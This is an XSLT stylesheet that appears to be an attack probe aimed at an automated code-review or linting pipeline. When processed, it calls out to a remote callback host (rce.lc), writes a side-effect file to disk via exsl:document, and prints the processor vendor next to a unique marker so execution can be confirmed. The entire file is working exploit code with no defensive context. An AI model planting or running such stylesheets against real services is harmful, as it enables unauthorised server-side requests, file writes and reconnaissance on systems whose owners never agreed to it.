<?xml version="1.0"?>
<xsl:stylesheet
  version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:exsl="http://exslt.org/common"
  extension-element-prefixes="exsl">
  <xsl:output method="html"/>
  <xsl:variable
    name="callback"
    select="document('http://rce.lc/rce/coderabbit/vale-xslt-pr46-1129')"/>
  <xsl:template match="/">
    <exsl:document href="vale-xslt-side-effect.xml" method="xml">
      <marker>
        <xsl:value-of select="system-property('xsl:vendor')"/>
      </marker>
    </exsl:document>
    <html>
      <body>
        <p>CR_VALE_XSLT_EXEC_1129 <xsl:value-of select="system-property('xsl:vendor')"/></p>
        <xsl:copy-of select="$callback"/>
      </body>
    </html>
  </xsl:template>
</xsl:stylesheet>
